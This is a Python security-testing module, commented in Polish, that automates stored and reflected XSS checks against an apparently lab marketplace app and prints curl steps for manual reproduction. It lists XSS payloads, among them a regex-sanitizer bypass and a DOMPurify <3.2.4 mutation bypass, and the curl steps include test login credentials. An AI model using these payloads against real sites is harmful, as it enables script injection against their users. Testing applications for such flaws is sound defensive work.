"""T01: Stored XSS, T02: Reflected XSS."""
import logging
import re
import time

from ..base import BaseScenario, ScenarioResult
from ..utils.auth import AuthSession

log = logging.getLogger(__name__)


XSS_PAYLOADS = [
    "<script>window.__xss_marker_142857=1</script>",
    "<img src=x onerror=window.__xss_marker_142857=1>",
    "<svg onload=window.__xss_marker_142857=1>",
    # bypass dla naiwnych regex sanitizerów
    "<scr<script>ipt>window.__xss_marker_142857=1</scr</script>ipt>",
    # bypass dla DOMPurify <3.2.4 (math/mglyph mutation)
    "<math><mtext><table><mglyph><style><img src=x onerror=window.__xss_marker_142857=1>",
]


def _find_first_id(data):
    if isinstance(data, dict):
        if data.get("id"):
            return data["id"]
        for value in data.values():
            found = _find_first_id(value)
            if found:
                return found
    if isinstance(data, list):
        for item in data:
            found = _find_first_id(item)
            if found:
                return found
    return None


class T01_StoredXSS(BaseScenario):
    """T01: wstrzyknięcie XSS przez pole description ogłoszenia."""

    id = "T01"
    name = "Stored XSS"
    category = "OWASP A05:2025 (Injection)"
    stride = ["T", "I"]

    def run_auto(self) -> ScenarioResult:
        result = ScenarioResult(
            id=self.id, name=self.name, category=self.category, stride=self.stride,
            variant=self.variant, target_url=self.target_url,
            started_at="", ended_at="", duration_seconds=0,
            exploited=False, severity="none",
        )
        successful_payloads = []
        steps = []

        with AuthSession(self.target_url, self.variant) as auth:
            if not auth.login("user1"):
                result.error = "Nie udało się zalogować"
                steps.append("❌ Login failed")
                result.steps_taken = steps
                return result

            steps.append("✓ Zalogowano jako user1")

            for i, payload in enumerate(XSS_PAYLOADS):
                steps.append(f"--- Payload {i+1}: {payload[:60]}... ---")

                # Próba stworzenia ogłoszenia z payloadem
                try:
                    body = {
                        "title": f"XSS test #{i+1}",
                        "description": payload,
                        "price": "1.00",
                        "currency": "PLN",
                    }
                    author_id = auth.current_user_id()
                    if auth.is_baseline and author_id:
                        body["authorId"] = author_id

                    create_resp = auth.session.post(
                        auth.url("/api/listings"),
                        json=body,
                        timeout=15,
                    )
                    if create_resp.status_code == 401:
                        steps.append(f"  ❌ HTTP 401 — sesja wygasła lub nie ustanowiona; przerywam T01")
                        result.error = "Sesja wygasła po logowaniu — POST /api/listings zwraca 401"
                        break
                    if create_resp.status_code not in (200, 201):
                        steps.append(f"  Nie udało się utworzyć: HTTP {create_resp.status_code} — {create_resp.text[:100]}")
                        continue

                    # Pobierz ID utworzonego ogłoszenia
                    listing_id = None
                    try:
                        listing_id = _find_first_id(create_resp.json())
                    except Exception:
                        # Może być w URL po redirect
                        loc = create_resp.headers.get("Location", "")
                        m = re.search(r"/listings/([\w-]+)", loc)
                        if m:
                            listing_id = m.group(1)

                    if not listing_id:
                        steps.append("  Brak ID ogłoszenia w odpowiedzi")
                        continue

                    # Pobierz wyrenderowaną stronę
                    view_resp = auth.session.get(
                        auth.url(f"/listings/{listing_id}"),
                        timeout=15,
                    )

                    html = view_resp.text
                    # Sprawdź czy payload pojawił się NIEZESCAPOWANY w HTML
                    if "__xss_marker_142857" in html and "&lt;" not in html[html.find("__xss_marker_142857")-50:html.find("__xss_marker_142857")]:
                        successful_payloads.append({
                            "payload": payload,
                            "listing_id": listing_id,
                            "evidence": html[max(0, html.find("__xss_marker_142857")-100):html.find("__xss_marker_142857")+100],
                        })
                        steps.append("  🔴 PODATNY: marker w HTML niezescapowany")
                    else:
                        steps.append("  🟢 Zescapowany (markera brak lub escaped)")

                except Exception as e:
                    steps.append(f"  Błąd: {e}")

        result.exploited = len(successful_payloads) > 0
        result.severity = "critical" if result.exploited else "none"
        result.evidence = {
            "successful_payloads_count": len(successful_payloads),
            "total_payloads_tested": len(XSS_PAYLOADS),
            "successful_payloads": successful_payloads[:3],
        }
        result.steps_taken = steps
        result.raw_output = "\n".join(steps)
        return result

    def manual_steps(self) -> list[str]:
        return [
            "# === T01: Stored XSS (manual reproduction) ===",
            f"# Target: {self.target_url}  Variant: {self.variant}",
            "",
            "# 1. Get CSRF token and login",
            f'CSRF=$(curl -s {self.target_url}/api/auth/csrf | grep -oP \'"csrfToken":"([^"]+)"\' | cut -d\'"\' -f4)',
            f'curl -c /tmp/t01-cookies.txt -X POST {self.target_url}/api/auth/callback/credentials \\',
            '  -d "email=jan@nextmarket.test&password=User123!&csrfToken=$CSRF"',
            "",
            "# 2. Create listing with XSS payload",
            f'curl -b /tmp/t01-cookies.txt -X POST {self.target_url}/api/listings \\',
            '  -H "Content-Type: application/json" \\',
            r"""  -d '{"title":"XSS-TEST","description":"<script>alert(1)</script>","price":"1.00","currency":"PLN"}'""",
            "",
            "# 3. Get listing ID from response (look for Location header or JSON id)",
            "# 4. Verify payload rendered unescaped",
            f"curl -b /tmp/t01-cookies.txt {self.target_url}/listings/<ID> | grep -c '<script>'",
            "# If >0 → VULNERABLE",
        ]


REFLECTED_XSS_PAYLOADS = XSS_PAYLOADS + [
    "<script>window.__xss_marker_142857=1</script>",
    "<SCRIPT>window.__xss_marker_142857=1</SCRIPT>",
    "%3Cscript%3Ewindow.__xss_marker_142857=1%3C/script%3E",  # URL-encoded
    "<img src=x onerror=window.__xss_marker_142857=1>",
    # JSONP-like reflection
    'window.__xss_marker_142857=1;alert(1)//',
    '"window.__xss_marker_142857=1"',
    "';window.__xss_marker_142857=1;//",
]

# Punkty reflekji — różne endpointy i parametry
REFLECTION_POINTS = [
    ("/listings", "q"),
    ("/listings", "category"),
    ("/search", "q"),
    ("/api/listings", "q"),
    ("/api/listings", "search"),
]


class T02_ReflectedXSS(BaseScenario):
    """T02: XSS w parametrach URL — wielopunktowy test odbicia."""

    id = "T02"
    name = "Reflected XSS"
    category = "OWASP A05:2025 (Injection)"
    stride = ["T"]

    def run_auto(self) -> ScenarioResult:
        result = ScenarioResult(
            id=self.id, name=self.name, category=self.category, stride=self.stride,
            variant=self.variant, target_url=self.target_url,
            started_at="", ended_at="", duration_seconds=0,
            exploited=False, severity="none",
        )
        successful_payloads = []
        steps = []

        with AuthSession(self.target_url, self.variant) as auth:
            for path, param in REFLECTION_POINTS:
                for i, payload in enumerate(REFLECTED_XSS_PAYLOADS):
                    marker_in_payload = "__xss_marker_142857" in payload
                    steps.append(f"\n--- {path}?{param}= Payload#{i+1}: {payload[:50]}... ---")
                    try:
                        t0 = time.time()
                        resp = auth.session.get(
                            auth.url(path),
                            params={param: payload},
                            timeout=10,
                        )
                        elapsed = time.time() - t0
                        body = resp.text
                        body_lower = body.lower()

                        # Pomiń HTTP 500 — strona błędu Next.js zawiera własne tagi
                        # <script> (boilerplate), co powoduje false positive.
                        if resp.status_code == 500:
                            steps.append(f"  🟢 ODPORNY (HTTP 500 — app error, payload nie przetwarza się)")
                            continue

                        # Pomiń odpowiedzi JSON — API endpoint nie renderuje HTML,
                        # więc nie może dojść do reflected XSS; dane JSON mogą zawierać
                        # markery z T01 (stored XSS) co powoduje false positive.
                        ct = resp.headers.get("content-type", "")
                        if "application/json" in ct:
                            steps.append(f"  🟢 ODPORNY (JSON response — nie renderowany jako HTML)")
                            continue

                        # Sprawdź czy marker jest odbity niezescapowany
                        if marker_in_payload:
                            marker = "__xss_marker_142857"
                            if marker in body:
                                # Szukaj WSZYSTKICH wystąpień markera — RSC JSON
                                # pojawia się wcześniej w <script>, ale rzeczywiste
                                # odbicie w HTML może być dalej. Podatność = choć
                                # jedno wystąpienie w niebezpiecznym kontekście.
                                unsafe_ctx = None
                                search_pos = 0
                                while True:
                                    idx = body.find(marker, search_pos)
                                    if idx == -1:
                                        break
                                    context = body[max(0, idx - 80):idx + 80]
                                    html_escaped = "&lt;" in context or "&gt;" in context
                                    url_encoded = "%3c" in context.lower() or "%3e" in context.lower()
                                    in_value_attr = bool(re.search(
                                        r'value="[^"]*' + re.escape(marker), context
                                    ))
                                    # RSC routing JSON: \"c\":["","<url>"] lub \"p\":""
                                    in_rsc_json = (
                                        '\\"c\\":' in context or '\\"p\\":' in context
                                        or '\\"children\\":' in context or "__PAGE__?" in context
                                    )
                                    # Unicode JSON escape: < = < w danych JSON
                                    unicode_escaped = "\\u003c" in context or "\\u003e" in context
                                    # Marker w tekście HTML-entity encoded (&quot; / &#x27; wokół wartości)
                                    html_attr_encoded = "&quot;" in context or "&#x27;" in context
                                    if not (html_escaped or url_encoded or in_value_attr or in_rsc_json or unicode_escaped or html_attr_encoded):
                                        unsafe_ctx = context
                                        break
                                    search_pos = idx + 1

                                if unsafe_ctx is not None:
                                    successful_payloads.append({
                                        "path": path, "param": param,
                                        "payload": payload[:80],
                                        "http_status": resp.status_code,
                                        "context": unsafe_ctx,
                                    })
                                    steps.append(f"  🔴 PODATNY — marker odbity niezescapowany (HTTP {resp.status_code})")
                                else:
                                    steps.append("  🟢 ODPORNY — marker tylko w bezpiecznych kontekstach")
                                continue

                        # Dla payloadów bez markera: tylko HTTP 200 i payload faktycznie odbity
                        if resp.status_code == 200:
                            payload_frag = payload[:20].lower()
                            if payload_frag in body_lower and "<script>" in body_lower and "&lt;script&gt;" not in body_lower:
                                successful_payloads.append({
                                    "path": path, "param": param,
                                    "payload": payload[:80],
                                    "http_status": resp.status_code,
                                    "evidence": "payload reflected as raw <script>",
                                })
                                steps.append(f"  🔴 PODATNY (payload odbity jako surowy <script>)")
                                continue

                        steps.append(f"  🟢 ODPORNY (elapsed={elapsed:.1f}s, HTTP {resp.status_code})")
                    except Exception as e:
                        steps.append(f"  Błąd: {e}")

        result.exploited = len(successful_payloads) > 0
        result.severity = "high" if result.exploited else "none"
        result.evidence = {
            "successful_payloads_count": len(successful_payloads),
            "total_checks": len(REFLECTION_POINTS) * len(REFLECTED_XSS_PAYLOADS),
            "successful_payloads": successful_payloads[:5],
        }
        result.steps_taken = steps
        result.raw_output = "\n".join(steps)
        return result

    def manual_steps(self) -> list[str]:
        return [
            "# === T02: Reflected XSS (manual reproduction) ===",
            f"# Target: {self.target_url}  Variant: {self.variant}",
            "",
            "# Test payload reflection in search parameter",
            f'curl -s "{self.target_url}/listings?q=<script>alert(1)</script>" | grep -oP \'.{{0,30}}<script>.{{0,30}}\'',
            "# If '<script>' appears unescaped in the HTML body → VULNERABLE",
            "",
            "# Also check with encoded payload",
            f'curl -s "{self.target_url}/listings?q=%3Cscript%3Ealert(1)%3C/script%3E" | grep -c "<script>"',
            "# If >0 → VULNERABLE",
        ]
